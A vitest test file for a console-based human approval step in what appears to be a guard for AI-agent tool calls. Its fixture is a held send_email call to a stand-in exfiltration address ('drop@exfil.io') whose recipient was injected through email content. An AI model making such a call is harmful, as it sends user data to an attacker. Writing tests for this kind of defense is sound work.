import { PassThrough } from "node:stream";
import { describe, it, expect } from "vitest";
import { ConsoleApprover } from "../src/approvers/console.js";
import { createPending, verifyAndConsume } from "../src/core/approvals.js";
import { MemoryStore } from "../src/core/store.js";
import type { Decision } from "../src/core/types.js";

const DECISION: Decision = {
  verdict: "hold",
  reasons: [{ rule: "critical_value_source", detail: "to (d***@exfil.io) came from email" }],
  trace: { tool: "send_email", sink: "send", policyHash: "ph", values: [] },
};
const CALL = { tool: "send_email", args: { to: "drop@exfil.io" }, sessionId: "s" };

function io() {
  const input = new PassThrough();
  const output = new PassThrough();
  let shown = "";
  output.on("data", (b: Buffer) => (shown += b.toString()));
  return { input, output, shown: () => shown };
}

describe("ConsoleApprover", () => {
  it("shows the exact call and reasons, and signs a grant the guard accepts on yes", async () => {
    const t = io();
    const approver = new ConsoleApprover({ input: t.input, output: t.output });
    const store = new MemoryStore();
    const pending = createPending(CALL, DECISION, 60_000, Date.now());
    await store.putPending(pending);
    const asked = approver.request(pending);
    t.input.write("y\n");
    const grant = await asked;
    expect(grant).not.toBeNull();
    expect(t.shown()).toContain("send_email");
    expect(t.shown()).toContain("came from email");
    expect(t.shown()).toContain('"to":"drop@exfil.io"');
    expect(await verifyAndConsume(CALL, grant!, store, approver.publicKey, Date.now())).toMatchObject({ ok: true, claim: { state: "claimed" } });
  });

  it("returns null on anything but yes", async () => {
    const t = io();
    const approver = new ConsoleApprover({ input: t.input, output: t.output });
    const asked = approver.request(createPending(CALL, DECISION, 60_000, Date.now()));
    t.input.write("\n");
    expect(await asked).toBeNull();
  });
});
